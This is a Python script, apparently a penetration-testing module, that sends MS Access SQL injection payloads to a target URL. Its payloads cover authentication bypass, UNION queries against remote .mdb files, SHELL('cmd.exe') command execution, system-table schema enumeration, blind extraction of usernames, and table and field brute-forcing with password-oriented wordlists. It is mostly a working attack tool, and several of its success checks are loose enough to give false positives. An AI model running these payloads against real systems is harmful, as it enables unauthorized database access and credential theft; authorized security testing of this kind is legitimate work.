#!/usr/bin/env python3
"""
msaccess_sqli_test.py

MS Access SQL Injection Testing Module
Tests MS Access-specific SQL injection techniques

Includes:
- MS Access fingerprinting
- Null byte injection
- TOP/LAST operators
- String concatenation
- Attributes enumeration
- Database schema extraction
- Blind SQL injection
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import re

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# MS Access fingerprinting payloads
MSACCESS_FINGERPRINT = [
    "'",
    '"',
    "''",
    '""',
]

# MS Access-specific payloads
MSACCESS_PAYLOADS = {
    'auth_bypass_basic': [
        "' OR '1'='1",
        "' OR '1'='1'--",
        "' OR 1=1--",
        "admin' OR '1'='1",
    ],
    'auth_bypass_union_share': [
        "' UNION SELECT name,password FROM table1 IN '\\\\share\\test\\test.mdb'",
        "' UNION SELECT '0test','0test' FROM customers IN 'C:\\winnt\\Help\\iisHelp\\iis\\htm\\tutorial\\eecustmr.mdb'",
    ],
    'command_execution': [
        "|SHELL(\"cmd.exe /c dir > c:\\test.txt\")|",
        "|SHELL(\"cmd.exe /c whoami\")|",
    ],
    'null_byte': [
        "admin'%00",
        "admin'%16",
        "1'%00",
        "1'%16",
    ],
    'top_operator': [
        "1' UNION SELECT TOP 1 name FROM appsTable%00",
        "1' UNION SELECT TOP 3 * FROM users%00",
        "1' UNION SELECT TOP 1 username, password FROM users%00",
    ],
    'last_operator': [
        "1' UNION SELECT LAST(*) FROM users%00",
        "1' UNION SELECT LAST(username) FROM users%00",
    ],
    'string_concatenation': [
        "1' UNION SELECT 'a'&'b'%00",
        "1' UNION SELECT 'a'+'b'%00",
        "1' UNION SELECT CHR(65)&CHR(66)%00",
    ],
    'functions': [
        "1' AND LEN('test')=4%00",
        "1' AND ASC('A')=65%00",
        "1' AND CHR(65)='A'%00",
        "1' AND MID('abc',1,1)='a'%00",
        "1' AND IIF(1=1,'a','b')='a'%00",
        "1' AND INSTR('test','e')=2%00",
        "1' AND LEFT('test',2)='te'%00",
        "1' AND RIGHT('test',2)='st'%00",
        "1' AND UCase('test')='TEST'%00",
        "1' AND LCase('TEST')='test'%00",
        "1' AND TRIM(' test ')='test'%00",
        "1' AND VAL('123')=123%00",
    ],
    'schema_enumeration': [
        "' GROUP BY Id%00",
        "' GROUP BY username%00",
        "1' UNION SELECT Name FROM MSysObjects WHERE Type = 1%00",
        "1' UNION SELECT Name FROM MSysACEs%00",
        "1' UNION SELECT Name FROM MSysQueries%00",
        "1' UNION SELECT Name FROM MSysRelationships%00",
        "1' UNION SELECT Name FROM MSysAccessXML%00",
    ],
    'path_disclosure': [
        "test' UNION SELECT names FROM MSysObjects IN '.'",
        "test' UNION SELECT name FROM MSysObjects IN '\\proof'",
        "test' UNION SELECT name FROM MSysObjects IN '\\proof.txt'",
        "test' UNION SELECT name FROM MSysObjects IN '\\nopath\\sqlerr'",
        "test' UNION SELECT name FROM MSysObjects IN '\\inetpub\\sqlerr'",
    ],
    'file_verification': [
        "test' UNION SELECT name FROM MSysObjects IN '\\proof'",
        "test' UNION SELECT name FROM MSysObjects IN '\\proof.txt'",
        "test' UNION SELECT name FROM MSysObjects IN 'C:\\Windows\\System32'",
    ],
    'blind_sqli': [
        "1' AND IIF((select MID(LAST(username),1,1) from (select TOP 1 username from users))='a',0,'no')%00",
        "1' AND 'a'=IIF((select MID(LAST(username),1,1) from (select TOP 1 username from users))='a','a','b')%00",
        "1' AND LEN((select TOP 1 username from users))>0%00",
    ],
    'table_bruteforce': [
        "' UNION SELECT 1 FROM users%00",
        "' UNION SELECT 1 FROM admin%00",
        "' UNION SELECT 1 FROM accounts%00",
        "' AND (SELECT TOP 1 1 FROM users)%00",
    ],
    'field_bruteforce': [
        "' UNION SELECT username,1,1 FROM users%00",
        "' UNION SELECT password,1,1 FROM users%00",
        "' UNION SELECT id,1,1 FROM users%00",
    ],
    'webroot_disclosure': [
        "' UNION SELECT 1 FROM ThisIsAFakeName.FakeTable%00",
        "' UNION SELECT 1 FROM FakeName.FakeTable%00",
    ],
    'make_zero_rows': [
        "' AND 1=0 UNION SELECT AttrName1,AttrName2 FROM validTableName%00",
    ],
}

def test_msaccess_fingerprint(endpoint_url, param_name, session):
    """Test for MS Access database fingerprinting."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'msaccess_detected': False,
        'error_message': None,
        'error': None
    }
    
    for payload in MSACCESS_FINGERPRINT:
        try:
            if '?' in endpoint_url:
                test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
            else:
                test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
            
            resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
            
            # Check for MS Access error messages
            msaccess_errors = [
                'Microsoft JET Database Engine',
                'Microsoft Office Access Database Engine',
                'com_exception',
                'JET Database',
                '80040e14',
            ]
            
            for error in msaccess_errors:
                if error in resp.text:
                    result['msaccess_detected'] = True
                    result['error_message'] = error
                    return result
        except:
            pass
    
    return result

def test_msaccess_payload(endpoint_url, param_name, payload, payload_type, session):
    """Test MS Access SQL injection with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'payload_type': payload_type,
        'status_code': None,
        'sqli_detected': False,
        'error_based': False,
        'blind_detected': False,
        'schema_disclosed': False,
        'path_disclosed': False,
        'command_execution': False,
        'error_message': None,
        'error': None
    }
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        resp = session.get(test_url, timeout=15, verify=False, allow_redirects=True)
        result['status_code'] = resp.status_code
        
        # Check for SQL injection indicators
        # 1. MS Access error messages
        msaccess_errors = [
            'Microsoft JET Database Engine',
            'Microsoft Office Access Database Engine',
            'com_exception',
            'JET Database',
            '80040e14',
            'syntax error',
            'Invalid procedure call',
        ]
        
        for error in msaccess_errors:
            if error in resp.text:
                result['sqli_detected'] = True
                result['error_based'] = True
                result['error_message'] = error
                break
        
        # 2. Schema enumeration indicators
        schema_indicators = [
            'MSysObjects',
            'MSysACEs',
            'MSysQueries',
            'MSysRelationships',
            'MSysAccessXML',
            'GROUP BY',
            'column',
            'field',
        ]
        
        if any(indicator in resp.text for indicator in schema_indicators):
            if result['error_based']:
                result['schema_disclosed'] = True
        
        # 3. Path disclosure indicators
        path_indicators = [
            'cannot open the file',
            'already opened exclusively',
            'need permission to view',
            'is not a valid path',
            'Could not find file',
            'Unrecognized database format',
            'system32',
            'inetpub',
            'C:\\',
        ]
        
        if any(indicator in resp.text for indicator in path_indicators):
            result['sqli_detected'] = True
            result['path_disclosed'] = True
        
        # 4. Command execution indicators (older MS Access)
        command_indicators = [
            'SHELL',
            'cmd.exe',
            'dir',
            'whoami',
        ]
        
        if any(indicator in resp.text.upper() for indicator in command_indicators):
            result['command_execution'] = True
            result['sqli_detected'] = True
        
        # 3. Blind SQL injection detection
        if 'IIF' in payload.upper() or 'MID' in payload.upper():
            # Check for different response patterns
            if result['status_code'] in [200, 500]:
                # Store response for comparison
                result['response_length'] = len(resp.text)
                result['blind_detected'] = True
        
        # 4. Data extraction indicators
        data_indicators = [
            'username',
            'password',
            'admin',
            'user',
        ]
        
        # If we see data that might be from database
        if any(indicator in resp.text.lower() for indicator in data_indicators):
            if result['status_code'] == 200 and len(resp.text) > 100:
                # Might be union-based data extraction
                result['sqli_detected'] = True
    
    except requests.exceptions.Timeout:
        result['error'] = 'Timeout'
    except Exception as e:
        result['error'] = str(e)
    
    return result

# MS Access table/field wordlist for bruteforcing
MSACCESS_WORDLIST = {
    'tables': [
        'account', 'accnts', 'accnt', 'user_id', 'members', 'usrs', 'usr2', 'accounts',
        'admin', 'admins', 'adminlogin', 'auth', 'authenticate', 'authentication',
        'customers', 'customer', 'config', 'conf', 'cfg',
        'hash', 'login', 'logout', 'loginout', 'log',
        'member', 'memberid', 'password', 'pass_hash', 'pass', 'passwd', 'passw',
        'pword', 'pwrd', 'pwd', 'store', 'store1', 'store2', 'store3', 'store4',
        'setting', 'username', 'name', 'user', 'user_name', 'user_username',
        'uname', 'user_uname', 'usern', 'user_usern', 'un', 'user_un',
        'usrnm', 'user_usrnm', 'usr', 'usernm', 'user_usernm', 'user_nm',
        'users', 'orders', 'products', 'items', 'data', 'info',
    ],
    'fields': [
        'id', 'user_id', 'username', 'name', 'user_name', 'user_username',
        'uname', 'user_uname', 'usern', 'user_usern', 'un', 'user_un',
        'usrnm', 'user_usrnm', 'usr', 'usernm', 'user_usernm', 'user_nm',
        'password', 'pass_hash', 'pass', 'passwd', 'passw', 'pword', 'pwrd',
        'pwd', 'user_password', 'userpass', 'user_pass', 'user_pword',
        'user_passw', 'user_pwrd', 'user_pwd', 'user_passwd',
        'email', 'mail', 'e_mail', 'email_address',
        'admin', 'is_admin', 'admin_flag', 'role', 'user_role',
        'created', 'created_at', 'updated', 'updated_at',
    ],
}

def brute_table_name(endpoint_url, param_name, table_list, session):
    """Bruteforce MS Access table names."""
    results = []
    
    for table_name in table_list[:10]:  # Limit to 10 for testing
        payload = f"' UNION SELECT 1 FROM {table_name}%00"
        result = {
            'table_name': table_name,
            'payload': payload,
            'exists': False,
            'error': None
        }
        
        try:
            if '?' in endpoint_url:
                test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
            else:
                test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
            
            resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
            
            # Check for table existence indicators
            # If table exists, we get column mismatch error (different from syntax error)
            column_error = 'column' in resp.text.lower() or 'field' in resp.text.lower()
            syntax_error = 'syntax' in resp.text.lower() or 'Microsoft JET' in resp.text
            
            if column_error and not syntax_error:
                result['exists'] = True
            elif not syntax_error and resp.status_code == 200:
                # Might exist if no error
                result['exists'] = True
        
        except Exception as e:
            result['error'] = str(e)
        
        results.append(result)
    
    return results

def brute_field_name(endpoint_url, param_name, table_name, field_list, session):
    """Bruteforce MS Access field names."""
    results = []
    
    for field_name in field_list[:10]:  # Limit to 10 for testing
        payload = f"' UNION SELECT {field_name},1,1 FROM {table_name}%00"
        result = {
            'table_name': table_name,
            'field_name': field_name,
            'payload': payload,
            'exists': False,
            'error': None
        }
        
        try:
            if '?' in endpoint_url:
                test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
            else:
                test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
            
            resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
            
            # If field exists, no syntax error
            syntax_error = 'syntax' in resp.text.lower() or 'Microsoft JET' in resp.text
            
            if not syntax_error and resp.status_code == 200:
                result['exists'] = True
        
        except Exception as e:
            result['error'] = str(e)
        
        results.append(result)
    
    return results

def test_blind_sqli_character(endpoint_url, param_name, char_position, char_value, session):
    """Test blind SQL injection to extract a specific character."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'char_position': char_position,
        'char_value': char_value,
        'match_found': False,
        'error': None
    }
    
    # Construct blind SQLi payload
    # Example: IIF((select MID(LAST(username),1,1) from (select TOP 1 username from users))='a','a','b')
    payload = f"1' AND 'a'=IIF((select MID(LAST(username),{char_position},1) from (select TOP 1 username from users))='{char_value}','a','b')%00"
    
    try:
        if '?' in endpoint_url:
            test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
        else:
            test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
        
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        
        # If character matches, query returns 'a', otherwise 'b'
        # If 'a' matches, we might get different response
        if resp.status_code == 200:
            # Check if response indicates match
            # In blind SQLi, we compare response lengths or error patterns
            result['response_length'] = len(resp.text)
            result['status_code'] = resp.status_code
            
            # If no error, might be a match
            if 'error' not in resp.text.lower() and 'exception' not in resp.text.lower():
                result['match_found'] = True
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 msaccess_sqli_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 msaccess_sqli_test.py http://target.com /page.asp id")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/page.asp'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'id'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"msaccess_sqli_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("MS Access SQL Injection Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing MS Access-specific SQL injection")
    print("    Includes: null byte, TOP/LAST, schema enum, blind SQLi")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'MSAccessSQLiTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Step 1: Fingerprint MS Access
    print("[*] Fingerprinting MS Access database...")
    fingerprint_result = test_msaccess_fingerprint(full_endpoint, param_name, session)
    all_results.append({
        'type': 'fingerprint',
        'result': fingerprint_result
    })
    
    if fingerprint_result.get('msaccess_detected'):
        print(f"  [✓] MS Access detected: {fingerprint_result.get('error_message')}")
    else:
        print("  [!] MS Access not confirmed (may still be vulnerable)")
    
    # Step 2: Test MS Access-specific payloads
    print("\n[*] Testing MS Access-specific SQL injection techniques...")
    for payload_type, payloads in MSACCESS_PAYLOADS.items():
        print(f"  → {payload_type}...")
        for payload in payloads[:2]:  # Limit to 2 per type
            result = test_msaccess_payload(full_endpoint, param_name, payload, payload_type, session)
            all_results.append(result)
            
            if result.get('sqli_detected'):
                print(f"    [CRITICAL] {payload_type}: SQL injection detected!")
                if result.get('error_based'):
                    print(f"      Error-based SQLi confirmed")
                if result.get('schema_disclosed'):
                    print(f"      Database schema disclosed")
                if result.get('blind_detected'):
                    print(f"      Blind SQLi possible")
    
    # Step 3: Test table name bruteforcing
    print("\n[*] Testing table name bruteforcing...")
    table_brute_results = brute_table_name(full_endpoint, param_name, MSACCESS_WORDLIST['tables'], session)
    found_tables = [r for r in table_brute_results if r.get('exists')]
    if found_tables:
        print(f"  [✓] Found {len(found_tables)} potential table(s):")
        for r in found_tables[:5]:  # Show first 5
            print(f"      - {r['table_name']}")
    all_results.extend([{'type': 'table_bruteforce', 'result': r} for r in table_brute_results])
    
    # Step 4: Test field name bruteforcing (if table found)
    if found_tables:
        test_table = found_tables[0]['table_name']
        print(f"\n[*] Testing field name bruteforcing for table '{test_table}'...")
        field_brute_results = brute_field_name(full_endpoint, param_name, test_table, MSACCESS_WORDLIST['fields'], session)
        found_fields = [r for r in field_brute_results if r.get('exists')]
        if found_fields:
            print(f"  [✓] Found {len(found_fields)} potential field(s):")
            for r in found_fields[:5]:  # Show first 5
                print(f"      - {r['field_name']}")
        all_results.extend([{'type': 'field_bruteforce', 'result': r} for r in field_brute_results])
    
    # Step 5: Test blind SQL injection (sample character extraction)
    print("\n[*] Testing blind SQL injection (character extraction)...")
    test_chars = ['a', 'A', '1', '0']  # Sample characters
    for char in test_chars:
        result = test_blind_sqli_character(full_endpoint, param_name, 1, char, session)
        result['test_type'] = 'blind_character_extraction'
        all_results.append(result)
        
        if result.get('match_found'):
            print(f"    [✓] Possible character match: '{char}' at position 1")
    
    # Save results
    summary_path = os.path.join(results_dir, 'msaccess_sqli_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'msaccess_detected': fingerprint_result.get('msaccess_detected', False),
            'total_tests': len(all_results),
            'sqli_detected': len([r for r in all_results if r.get('sqli_detected')]),
            'error_based': len([r for r in all_results if r.get('error_based')]),
            'blind_detected': len([r for r in all_results if r.get('blind_detected')]),
            'schema_disclosed': len([r for r in all_results if r.get('schema_disclosed')]),
            'tables_found': len([r for r in all_results if r.get('type') == 'table_bruteforce' and r.get('result', {}).get('exists')]),
            'fields_found': len([r for r in all_results if r.get('type') == 'field_bruteforce' and r.get('result', {}).get('exists')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  MS Access detected: {fingerprint_result.get('msaccess_detected', False)}")
    print(f"  Total tests: {len(all_results)}")
    print(f"  SQL injection detected: {len([r for r in all_results if r.get('sqli_detected')])}")
    print(f"  Error-based: {len([r for r in all_results if r.get('error_based')])}")
    print(f"  Blind SQLi: {len([r for r in all_results if r.get('blind_detected')])}")
    print(f"  Schema disclosed: {len([r for r in all_results if r.get('schema_disclosed')])}")
    print(f"  Tables found: {len([r for r in all_results if r.get('type') == 'table_bruteforce' and r.get('result', {}).get('exists')])}")
    print(f"  Fields found: {len([r for r in all_results if r.get('type') == 'field_bruteforce' and r.get('result', {}).get('exists')])}")

if __name__ == "__main__":
    main()

